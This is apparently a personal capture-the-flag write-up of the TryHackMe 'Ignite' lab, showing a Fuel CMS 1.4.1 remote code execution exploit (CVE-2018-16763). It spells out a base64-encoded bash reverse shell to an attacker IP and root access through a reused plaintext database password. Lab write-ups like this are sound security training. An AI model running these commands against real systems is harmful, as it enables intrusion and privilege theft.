# Ignite

| Field | Value |
| --- | --- |
| Platform | TryHackMe |
| Difficulty | Easy |
| Link | https://tryhackme.com/room/ignite |
| Plan phase | 1.3 Easy CTFs II |
| Date | 2026-12-16 |
| Time spent | ~1.5 h |

## Summary
Unauthenticated Remote Code Execution in **Fuel CMS 1.4.1** (CVE-2018-16763)
gives a www-data shell. Privilege escalation to root via plaintext database
credentials in the CMS config, reused as the root system password.

## Recon
```bash
nmap -sC -sV -oN nmap/initial 10.113.185.133
gobuster dir -u http://10.113.185.133 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```
**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 80 | HTTP | Apache 2.4.18 (Ubuntu) | Fuel CMS, title "Welcome to FUEL CMS" |

- `robots.txt` → `/fuel/` (admin panel)
- Home page footer: **Fuel CMS Version 1.4.1**

## Enumeration
Software + version identified → search for known exploits:
```bash
searchsploit fuel cms
# Fuel CMS 1.4.1 - Remote Code Execution (3) | php/webapps/50477.py
```

## Initial Access (Foothold)
Fuel CMS 1.4.1 RCE (CVE-2018-16763 — PHP code injection via the `filter`
parameter of a page). Using the interactive PoC:
```bash
searchsploit -m php/webapps/50477.py
python3 50477.py -u http://10.113.185.133
# Enter Command $ id  → www-data
```
Upgrade to a reverse shell. A raw bash one-liner fails because the `&`
characters break the HTTP/URL the exploit sends, so base64-encode it:
```bash
# attacker:
nc -lvnp 4444
echo 'bash -i >& /dev/tcp/10.113.112.88/4444 0>&1' | base64
# in the exploit prompt:
echo <BASE64> | base64 -d | bash
```
Stabilize:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
```

## Privilege Escalation
The user flag was not readable as www-data (dir permissions). Read the CMS
database config for credentials:
```bash
cat /var/www/html/fuel/application/config/database.php
# 'username' => 'root', 'password' => 'mememe'
```
Password reuse → escalate to root:
```bash
su root        # password: mememe
id             # uid=0(root)
```

## Flags
- [x] user — `/home/www-data/flag.txt` (not named `user.txt`)
- [x] root — `/root/root.txt`
- Privesc: DB password `mememe` reused for root

## Lessons Learned
- New technique or tool: Fuel CMS 1.4.1 RCE (CVE-2018-16763); base64-encoding
  a payload to bypass URL-breaking characters (`&`, spaces, `;`, `|`) in an
  HTTP-based RCE; password reuse (DB config → system root).
- Mistake to avoid next time:
  (1) raw bash reverse shell with `&` fails through a URL-based RCE — use a
  Python payload (no `&`) or base64-encode the command.
  (2) `find / -name user.txt` finding nothing doesn't mean no flag — the flag
  may be in an unreadable dir (privesc first) or named differently
  (here `flag.txt`). Use `-iname` and `*flag*` patterns.
- Add to Obsidian notes: always grep CMS config files for plaintext creds
  (`database.php`, `.env`, `config.php`) and try them for `su` / SSH —
  password reuse is one of the most common real-world privescs.

## References
- CVE-2018-16763 — Fuel CMS 1.4.1 RCE
- ExploitDB 50477